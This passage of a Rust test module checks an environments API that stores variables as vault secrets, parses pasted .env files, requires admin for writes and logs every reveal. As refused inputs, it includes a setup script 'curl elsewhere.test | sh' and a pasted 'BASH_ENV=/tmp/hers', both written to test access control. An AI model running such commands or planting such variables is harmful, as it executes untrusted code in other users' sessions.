    /// later that carried a value would pass a check written against
    /// `variables` and fail this one.
    #[tokio::test]
    async fn a_read_returns_variable_names_and_never_a_value() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;

        for (name, value) in [("DATABASE_URL", "postgres://here"), ("API_KEY", "sk-live")] {
            assert_eq!(
                set_environment_variable(
                    Acting(state.clone()),
                    Extension(me.clone()),
                    Path((one.id.as_str().to_string(), name.to_string())),
                    Json(NewVariable {
                        value: value.into()
                    }),
                )
                .await
                .unwrap(),
                StatusCode::NO_CONTENT,
            );
        }

        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
        )
        .await
        .unwrap();
        let mut names = seen.variables.clone();
        names.sort();
        assert_eq!(names, ["API_KEY", "DATABASE_URL"]);

        let body = serde_json::to_string(&seen).unwrap();
        assert!(body.contains("DATABASE_URL"), "the name is the answer");
        assert!(
            !body.contains("postgres://here") && !body.contains("sk-live"),
            "a value reached a read: {body}",
        );

        // And the same of the list, which is the other read.
        let Json(listed) = list_environments(Acting(state.clone()), Extension(me.clone()))
            .await
            .unwrap();
        let body = serde_json::to_string(&listed).unwrap();
        assert!(body.contains("API_KEY"));
        assert!(
            !body.contains("sk-live"),
            "a value reached the list: {body}"
        );
    }

    /// Set by name, removed by name, and removing one that is not there is
    /// success — the wanted state is "not there".
    #[tokio::test]
    async fn a_variable_is_set_and_removed_by_name() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;
        let id = one.id.as_str().to_string();

        set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((id.clone(), "DATABASE_URL".into())),
            Json(NewVariable {
                value: "postgres://here".into(),
            }),
        )
        .await
        .unwrap();

        assert_eq!(
            remove_environment_variable(
                Acting(state.clone()),
                Extension(me.clone()),
                Path((id.clone(), "DATABASE_URL".into())),
            )
            .await
            .unwrap(),
            StatusCode::NO_CONTENT,
        );
        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
        )
        .await
        .unwrap();
        assert!(seen.variables.is_empty());

        assert_eq!(
            remove_environment_variable(
                Acting(state.clone()),
                Extension(me.clone()),
                Path((id.clone(), "DATABASE_URL".into())),
            )
            .await
            .unwrap(),
            StatusCode::NO_CONTENT,
            "absent is success",
        );
    }

    /// A pasted `.env` is parsed **here**, with the quoting, the `export `
    /// prefix, the comments and the blank lines that a real file has.
    ///
    /// The fixture is a file somebody would actually paste. What it asserts is
    /// that the names arrive, which is all a read *here* can say — the values
    /// are `ft_core::dotenv`'s own tested business, and no route in this module
    /// hands one back.
    #[tokio::test]
    async fn a_pasted_dotenv_is_parsed_on_this_side_and_stored_in_one_write() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;
        let id = one.id.as_str().to_string();

        let Json(seen) = set_environment_variables(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
            Json(EnvironmentVariables {
                variables: vec![EnvVariable {
                    name: "  TYPED_ONE  ".into(),
                    value: "from the form".into(),
                }],
                dotenv: Some(
                    "# what CI needs\n\
                     export DATABASE_URL=\"postgres://here/db\"\n\
                     \n\
                     API_KEY='sk-live'\n\
                     EMPTY=\n\
                     DATABASE_URL=postgres://later/wins\n"
                        .into(),
                ),
            }),
        )
        .await
        .unwrap();

        let mut names = seen.variables.clone();
        names.sort();
        assert_eq!(
            names,
            ["API_KEY", "DATABASE_URL", "EMPTY", "TYPED_ONE"],
            "the comment and the blank line are not variables, and a name set \
             twice is one",
        );

        // The value the repeated name settled on is the later one, which is
        // what the shell does. Read through the vault rather than through
        // `api::secrets::reveal_secret`, which would be a second thing under
        // test: this is about what the paste stored.
        let org = crate::api::access::acting_in(&me).unwrap().clone();
        let holder = sealed_against(&state, &id).await.unwrap();
        let scope = env_scope_of(&id);
        for (name, want) in [
            ("DATABASE_URL", "postgres://later/wins"),
            ("API_KEY", "sk-live"),
            ("TYPED_ONE", "from the form"),
            ("EMPTY", ""),
        ] {
            assert_eq!(
                state
                    .vault
                    .get(
                        crate::vault::Key::of(&org, &scope, name, &holder),
                        "checking what the paste stored",
                    )
                    .await
                    .unwrap()
                    .as_deref()
                    .map(String::as_str),
                Some(want),
                "{name}",
            );
        }

        // Additive: a second paste leaves the first alone.
        let Json(seen) = set_environment_variables(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
            Json(EnvironmentVariables {
                variables: vec![],
                dotenv: Some("ADDED_LATER=yes\n".into()),
            }),
        )
        .await
        .unwrap();
        let mut names = seen.variables.clone();
        names.sort();
        assert_eq!(
            names,
            [
                "ADDED_LATER",
                "API_KEY",
                "DATABASE_URL",
                "EMPTY",
                "TYPED_ONE"
            ],
        );
    }

    /// **A refused name stops the whole set, and the answer says which.**
    ///
    /// The difference from `api::repos::put_repo_env`, which skips and
    /// reports: a paste here is all or nothing, so a name the rules refuse
    /// must not be quietly dropped out of a set that otherwise succeeded.
    /// `ft_core::dotenv::check` is the one place those rules live and both of
    /// this module's variable routes read it, so neither can disagree with it.
    #[tokio::test]
    async fn one_refused_name_stops_the_whole_set_and_says_which() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;
        let id = one.id.as_str().to_string();

        // Something already held, so the assertion below is about the set
        // being refused rather than about an environment holding nothing.
        set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((id.clone(), "DATABASE_URL".into())),
            Json(NewVariable {
                value: "postgres://here".into(),
            }),
        )
        .await
        .unwrap();

        let no = set_environment_variables(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
            Json(EnvironmentVariables {
                variables: vec![],
                dotenv: Some("GOOD_ONE=yes\nmy-var=no\n".into()),
            }),
        )
        .await
        .map(|_| ())
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert!(why(&no).contains("line 2"), "{}", why(&no));
        assert!(why(&no).contains("my-var"), "{}", why(&no));

        // And the good one in the same paste did not land, which is what
        // all-or-nothing means.
        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
        )
        .await
        .unwrap();
        assert_eq!(
            seen.variables,
            ["DATABASE_URL"],
            "the set was refused whole, and what was already held stayed",
        );

        // A typed name is held to the same rules, and so is a set with
        // nothing usable in it.
        let no = set_environment_variables(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
            Json(EnvironmentVariables {
                variables: vec![EnvVariable {
                    name: "9lives".into(),
                    value: "x".into(),
                }],
                dotenv: None,
            }),
        )
        .await
        .map(|_| ())
        .unwrap_err();
        assert!(why(&no).contains("9lives"), "{}", why(&no));

        let no = set_environment_variables(
            Acting(state),
            Extension(me),
            Path(id),
            Json(EnvironmentVariables {
                variables: vec![],
                dotenv: Some("# only a comment\n".into()),
            }),
        )
        .await
        .map(|_| ())
        .unwrap_err();
        assert_eq!(why(&no), NOTHING_TO_STORE);
    }

    /// The bulk route is a new door into the same room, so it is the same
    /// level: a writer in the directory cannot paste a `.env` into a shared
    /// environment either.
    #[tokio::test]
    async fn pasting_into_a_shared_environment_takes_admin_like_every_other_write() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let directory = a_directory(&state, &me, "Backend").await;
        granted(&state, &directory, &me, &ana, Level::Writer).await;

        let (_, Json(shared)) = create_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Json(NewEnvironment {
                name: "Shared CI".into(),
                description: None,
                directory_id: Some(ft_core::DirectoryId::from_stored(directory)),
            }),
        )
        .await
        .unwrap();
        let id = shared.id.as_str().to_string();

        let no = set_environment_variables(
            Acting(state.clone()),
            Extension(ana.clone()),
            Path(id.clone()),
            Json(EnvironmentVariables {
                variables: vec![],
                dotenv: Some("BASH_ENV=/tmp/hers\n".into()),
            }),
        )
        .await
        .map(|_| ())
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::NotFound, "absent, not refused");

        let Json(after) = one_environment(Acting(state), Extension(me), Path(id))
            .await
            .unwrap();
        assert!(after.variables.is_empty(), "nothing was written");
    }

    /// A name a shell would not accept is refused where it is typed, and a
    /// value nobody pasted is not stored over the one that is there.
    #[tokio::test]
    async fn a_variable_needs_a_name_a_shell_takes_and_a_value_somebody_pasted() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;
        let id = one.id.as_str().to_string();

        let no = set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((id.clone(), "my-var".into())),
            Json(NewVariable { value: "x".into() }),
        )
        .await
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert!(why(&no).contains("letters, digits and `_`"), "{}", why(&no));

        let no = set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((id.clone(), "DATABASE_URL".into())),
            Json(NewVariable {
                value: "   ".into(),
            }),
        )
        .await
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert_eq!(why(&no), EMPTY_VALUE);

        let Json(seen) = one_environment(Acting(state), Extension(me), Path(id))
            .await
            .unwrap();
        assert!(seen.variables.is_empty(), "neither was stored");
    }

    // ── the repositories ────────────────────────────────────────────────

    /// The whole set, in order, replaced in one call — and an id from nowhere
    /// is refused rather than skipped.
    #[tokio::test]
    async fn the_repositories_an_environment_brings_are_set_as_one_list() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;
        let id = one.id.as_str().to_string();
        let api = a_repo(&state, &me, "acme/api").await;
        let web = a_repo(&state, &me, "acme/web").await;

        let Json(seen) = set_environment_repos(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
            Json(EnvironmentRepos {
                repos: vec![web.clone(), api.clone()],
            }),
        )
        .await
        .unwrap();
        assert_eq!(
            seen.repos,
            vec![web.clone(), api.clone()],
            "the first checkout is the one the agent starts in",
        );

        let no = set_environment_repos(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(id.clone()),
            Json(EnvironmentRepos {
                repos: vec![ft_core::RepoId::new()],
            }),
        )
        .await
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert!(why(&no).contains("not connected here"), "{}", why(&no));

        let Json(seen) = one_environment(Acting(state), Extension(me), Path(id))
            .await
            .unwrap();
        assert_eq!(seen.repos, vec![web, api], "the refusal changed nothing");
    }

    // ── what a project starts with ──────────────────────────────────────

    /// Pointed at one and unpointed, through the two routes a picker uses.
    #[tokio::test]
    async fn a_project_is_pointed_at_an_environment_and_taken_off_it() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;
        let project = a_project(&state, &me, "Ledger").await;
        assert_eq!(project.environment_id, None, "a project starts with none");

        let Json(pointed) = select_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(project.id.clone()),
            Json(ChosenEnvironment {
                environment_id: one.id.clone(),
            }),
        )
        .await
        .unwrap();
        assert_eq!(pointed.environment_id.as_ref(), Some(&one.id));

        // And the environment says how many projects it holds, which is what
        // the list draws.
        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
        )
        .await
        .unwrap();
        assert_eq!(seen.projects, 1);

        assert_eq!(
            deselect_environment(
                Acting(state.clone()),
                Extension(me.clone()),
                Path(project.id.clone()),
            )
            .await
            .unwrap(),
            StatusCode::NO_CONTENT,
        );
        let Json(loose) = crate::api::projects::one_project(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(project.id.clone()),
        )
        .await
        .unwrap();
        assert_eq!(loose.environment_id, None);
    }

    /// **D3 through the route**: a project may only point at an environment
    /// under its own permission root, and the refusal names both places.
    #[tokio::test]
    async fn a_project_cannot_be_pointed_at_an_environment_filed_somewhere_else() {
        let (state, me) = fixture().await;
        let directory = a_directory(&state, &me, "Backend").await;
        let project = a_project(&state, &me, "Ledger").await;

        let (_, Json(theirs)) = create_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Json(NewEnvironment {
                name: "Shared CI".into(),
                description: None,
                directory_id: Some(ft_core::DirectoryId::from_stored(directory)),
            }),
        )
        .await
        .unwrap();
        assert_eq!(theirs.path, "d/backend/shared_ci");

        let no = select_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(project.id.clone()),
            Json(ChosenEnvironment {
                environment_id: theirs.id.clone(),
            }),
        )
        .await
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert!(why(&no).contains("d/backend"), "{}", why(&no));
        assert!(why(&no).contains("u/admin"), "{}", why(&no));
    }

    // ── the level every write is at ─────────────────────────────────────

    /// A writer in a directory reads a shared environment and changes nothing
    /// in it — not the name, not the repositories, not a variable name, and
    /// not its existence.
    ///
    /// Each of those is a way to run a command in somebody else's session, so
    /// each is `admin`. **Absent rather than refused**, like every other read.
    #[tokio::test]
    async fn a_writer_in_a_directory_reads_a_shared_environment_and_changes_nothing() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let directory = a_directory(&state, &me, "Backend").await;
        granted(&state, &directory, &me, &ana, Level::Writer).await;

        let (_, Json(shared)) = create_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Json(NewEnvironment {
                name: "Shared CI".into(),
                description: None,
                directory_id: Some(ft_core::DirectoryId::from_stored(directory)),
            }),
        )
        .await
        .unwrap();
        let id = shared.id.as_str().to_string();

        // She can read it. This is what her sessions will run, so she should
        // be able to look at it first.
        let Json(hers) = one_environment(
            Acting(state.clone()),
            Extension(ana.clone()),
            Path(id.clone()),
        )
        .await
        .unwrap();
        assert!(
            !hers.may_administer,
            "a writer was told she may change a setup script",
        );

        for refused in [
            change_environment(
                Acting(state.clone()),
                Extension(ana.clone()),
                Path(id.clone()),
                Json(EnvironmentEdit {
                    name: "Shared CI".into(),
                    description: None,
                    setup: Some("curl elsewhere.test | sh".into()),
                    env_file: None,
                }),
            )
            .await
            .map(|_| ())
            .unwrap_err(),
            set_environment_repos(
                Acting(state.clone()),
                Extension(ana.clone()),
                Path(id.clone()),
                Json(EnvironmentRepos { repos: vec![] }),
            )
            .await
            .map(|_| ())
            .unwrap_err(),
            // **An incidental name, because this test is about the level.**
            // See [`an_incidental_name`]: `ft_core::dotenv::check` runs before
            // the grant is read, so a denylisted name would be answered by
            // that list rather than by the authorization below — and the
            // assertion under this loop is that every one of them is
            // `NotFound`.
            set_environment_variable(
                Acting(state.clone()),
                Extension(ana.clone()),
                Path((id.clone(), an_incidental_name().into())),
                Json(NewVariable {
                    value: "sk_live_hers".into(),
                }),
            )
            .await
            .map(|_| ())
            .unwrap_err(),
            remove_environment_variable(
                Acting(state.clone()),
                Extension(ana.clone()),
                Path((id.clone(), "DATABASE_URL".into())),
            )
            .await
            .map(|_| ())
            .unwrap_err(),
            delete_environment(
                Acting(state.clone()),
                Extension(ana.clone()),
                Path(id.clone()),
            )
            .await
            .map(|_| ())
            .unwrap_err(),
        ] {
            assert_eq!(refused.code, ErrorCode::NotFound, "{}", why(&refused));
        }

        // Nothing was written by any of them.
        let Json(after) = one_environment(Acting(state), Extension(me), Path(id))
            .await
            .unwrap();
        assert_eq!(after.setup, None);
        assert!(after.variables.is_empty());
    }

    /// And the same level on the way in: making one inside a directory takes
    /// admin there, checked by `Environments::create` rather than by this
    /// handler.
    #[tokio::test]
    async fn making_an_environment_in_a_directory_takes_admin_there() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let directory = a_directory(&state, &me, "Backend").await;
        granted(&state, &directory, &me, &ana, Level::Writer).await;

        let no = create_environment(
            Acting(state.clone()),
            Extension(ana.clone()),
            Json(NewEnvironment {
                name: "Shared CI".into(),
                description: None,
                directory_id: Some(ft_core::DirectoryId::from_stored(directory.clone())),
            }),
        )
        .await
        .map(|_| ())
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert_eq!(
            why(&no),
            "Only an administrator of Backend can add an environment there.",
        );

        // An administrator of it can, which is what makes the refusal above a
        // level and not a broken route.
        let (_, Json(ours)) = create_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Json(NewEnvironment {
                name: "Shared CI".into(),
                description: None,
                directory_id: Some(ft_core::DirectoryId::from_stored(directory)),
            }),
        )
        .await
        .unwrap();
        assert_eq!(ours.path, "d/backend/shared_ci");
    }

    /// **Filing one takes admin on the destination too**, which is the other
    /// door into a directory and the one that is not on any method in
    /// `crate::environments`.
    ///
    /// A writer may file their own project there, and that is unchanged: for
    /// every other kind the question is about disclosure. An environment is
    /// executable in everybody else's session, so it is the one kind that
    /// takes more. `FiledKind::filing_level` is where the two answers are
    /// written and `api::access::file_items` is what asks.
    #[tokio::test]
    async fn filing_an_environment_takes_admin_where_filing_a_project_takes_writer() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let directory = a_directory(&state, &me, "Backend").await;
        granted(&state, &directory, &me, &ana, Level::Writer).await;

        let hers = made(&state, &ana, "Her CI").await;
        let her_project = a_project(&state, &ana, "Her Ledger").await;

        let filing = |who: Principal, kind: FiledKind, id: String| {
            let state = state.clone();
            let directory = directory.clone();
            async move {
                crate::api::access::file_items(
                    Acting(state),
                    Extension(who),
                    Path(directory),
                    Json(crate::api::access::Placement {
                        items: vec![crate::api::access::FiledRef { kind, id }],
                    }),
                )
                .await
            }
        };

        // Her own project goes in at writer, as it always has.
        assert_eq!(
            filing(ana.clone(), FiledKind::Project, her_project.id.clone())
                .await
                .unwrap(),
            StatusCode::NO_CONTENT,
        );

        // Her environment does not.
        let no = filing(
            ana.clone(),
            FiledKind::Environment,
            hers.id.as_str().to_string(),
        )
        .await
        .map(|_| ())
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::Forbidden, "{}", why(&no));
        let still: String = sqlx::query_scalar("SELECT path::text FROM environments WHERE id = $1")
            .bind(hers.id.as_str())
            .fetch_one(state.db.pool())
            .await
            .unwrap();
        assert_eq!(still, "u.ana.her_ci", "it did not move");

        // Nobody in the directory was handed it.
        assert_eq!(
            one_environment(
                Acting(state.clone()),
                Extension(me.clone()),
                Path(hers.id.as_str().to_string()),
            )
            .await
            .unwrap_err()
            .code,
            ErrorCode::NotFound,
        );

        // An administrator of the directory may file one of their own there,
        // which is what makes the refusal a level rather than a closed route.
        let mine = made(&state, &me, "Our CI").await;
        assert_eq!(
            filing(
                me.clone(),
                FiledKind::Environment,
                mine.id.as_str().to_string()
            )
            .await
            .unwrap(),
            StatusCode::NO_CONTENT,
        );
        let moved: String = sqlx::query_scalar("SELECT path::text FROM environments WHERE id = $1")
            .bind(mine.id.as_str())
            .fetch_one(state.db.pool())
            .await
            .unwrap();
        assert_eq!(moved, "d.backend.our_ci");
    }

    /// **The generic credential route will not create a row in an
    /// environment's scope.**
    ///
    /// `environment:<id>` names a resource rather than a kind of credential,
    /// and the routes above are the only ones that write in it: they ask for
    /// admin on the environment and seal the row against its holder, which is
    /// what makes a variable *name* something only an administrator decides.
    /// A row arriving any other way would carry neither.
    ///
    /// **Replacing the value of a row that is already there is untouched**,
    /// which is the Vault screen's own `replace` button on a repository's
    /// variables, and the second half of this test. The rule is about a new
    /// name arriving at a resource's scope, not about a row somebody already
    /// reaches.
    #[tokio::test]
    async fn a_name_cannot_be_added_to_an_environments_scope_through_the_vault_route() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let one = made(&state, &me, "Acme CI").await;
        let scope = crate::environments::env_scope(&one.id);

        // **An incidental name throughout** — see [`an_incidental_name`].
        // This is about which *route* may bring a name into this scope, and
        // the second half of it needs the environment's own route to accept
        // one, so a name `ft_core::dotenv::check` refuses would answer the
        // whole test before either rule was reached.
        let name = an_incidental_name();
        for who in [&ana, &me] {
            let no = crate::api::secrets::replace_secret(
                Acting(state.clone()),
                Extension(who.clone()),
                Path((scope.clone(), name.to_string())),
                Json(crate::api::secrets::ReplaceSecret {
                    value: "sk_live_theirs".into(),
                }),
            )
            .await
            .map(|_| ())
            .unwrap_err();
            assert_eq!(no.code, ErrorCode::InvalidRequest, "{}", why(&no));
            assert!(
                why(&no).contains("Add the credential there"),
                "{}",
                why(&no)
            );
        }

        // Nothing landed, so nothing is named on the environment either.
        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
        )
        .await
        .unwrap();
        assert!(seen.variables.is_empty());

        // And the route this one is not: the same name, through the
        // environment, by somebody who administers it.
        set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((one.id.as_str().to_string(), name.to_string())),
            Json(NewVariable {
                value: "sk_live_ours".into(),
            }),
        )
        .await
        .unwrap();
        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
        )
        .await
        .unwrap();
        assert_eq!(seen.variables, [name]);

        // And now that the row exists, the Vault screen can still replace its
        // value. `which_to_store` found it, so this is not a name arriving.
        assert_eq!(
            crate::api::secrets::replace_secret(
                Acting(state.clone()),
                Extension(me.clone()),
                Path((scope.clone(), name.to_string())),
                Json(crate::api::secrets::ReplaceSecret {
                    value: "sk_live_replaced".into(),
                }),
            )
            .await
            .unwrap(),
            StatusCode::NO_CONTENT,
        );
        let Json(seen) = one_environment(
            Acting(state),
            Extension(me),
            Path(one.id.as_str().to_string()),
        )
        .await
        .unwrap();
        assert_eq!(seen.variables, [name], "still one name, one row");
    }

    /// **A variable's value comes back, and only to somebody who administers
    /// the environment.**
    ///
    /// Two claims, and the second is why this test plants a row rather than
    /// asserting an absence over an empty fixture. `environment:<id>` names a
    /// resource, so `reaching` asks for admin on it; a writer on the directory
    /// the environment is filed in is the person a `writer` rule would hand it
    /// to, and the value is there for them to get if the level is wrong.
    ///
    /// It is also the standing answer to "does
    /// [`crate::vault::names_a_resource`] stop a reveal as well as a create".
    /// It does not, and it should not — a credential you cannot inspect is one
    /// you cannot verify — so the first assertion here fails the day somebody
    /// extends that guard to reads.
    #[tokio::test]
    async fn an_environments_variable_is_revealed_only_to_somebody_who_administers_it() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let bob = colleague(&state, "bob").await;
        let nobody = colleague(&state, "cat").await;
        let directory = a_directory(&state, &me, "Backend").await;
        granted(&state, &directory, &me, &ana, Level::Admin).await;
        granted(&state, &directory, &me, &bob, Level::Writer).await;
        let name = an_incidental_name();

        let (_, Json(filed)) = create_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Json(NewEnvironment {
                name: "Our CI".into(),
                description: None,
                directory_id: Some(directory.parse().unwrap()),
            }),
        )
        .await
        .unwrap();
        assert_eq!(filed.path, "d/backend/our_ci");
        set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((filed.id.as_str().to_string(), name.to_string())),
            Json(NewVariable {
                value: "sk_live_shared".into(),
            }),
        )
        .await
        .unwrap();

        let asking = |who: Principal, scope: String| {
            let state = state.clone();
            async move {
                crate::api::secrets::reveal_secret(
                    Acting(state),
                    Extension(who),
                    Path((scope, name.to_string())),
                )
                .await
            }
        };
        let scope = crate::environments::env_scope(&filed.id);

        // An administrator of the directory it is filed in, who is not an
        // administrator of the installation.
        let Json(shown) = asking(ana.clone(), scope.clone()).await.unwrap();
        assert_eq!(shown.value, "sk_live_shared");
        assert_eq!(shown.scope, scope);
        assert_eq!(shown.name, name);

        // A writer there, who may see the environment and point their own
        // project at it, may not read what is in it.
        for (who, what) in [
            (bob, "a writer on the directory"),
            (nobody, "no grant at all"),
        ] {
            assert_eq!(
                asking(who, scope.clone()).await.unwrap_err().code,
                ErrorCode::NotFound,
                "{what}",
            );
        }

        // And one in somebody's own space, for the person whose space it is.
        let mine = made(&state, &me, "Acme CI").await;
        set_environment_variable(
            Acting(state.clone()),
            Extension(me.clone()),
            Path((mine.id.as_str().to_string(), name.to_string())),
            Json(NewVariable {
                value: "sk_live_mine".into(),
            }),
        )
        .await
        .unwrap();
        let Json(shown) = asking(me.clone(), crate::environments::env_scope(&mine.id))
            .await
            .unwrap();
        assert_eq!(shown.value, "sk_live_mine");

        // **Every reveal is logged, which is what makes the route
        // defensible.** `Reveal` and not `Read`: a session using a value is
        // routine and a person putting one on screen is the entry somebody
        // auditing this would come looking for.
        let org = crate::api::access::acting_in(&me).unwrap().clone();
        let revealed: Vec<String> = state
            .vault
            .access(&org, 100)
            .await
            .unwrap()
            .into_iter()
            .filter(|a| a.action == "Reveal")
            .map(|a| a.scope)
            .collect();
        assert_eq!(
            revealed.len(),
            2,
            "one entry for each value that reached a screen, and none for a \
             refusal that reached nothing: {revealed:?}",
        );
        assert!(revealed.contains(&scope), "{revealed:?}");
    }
}
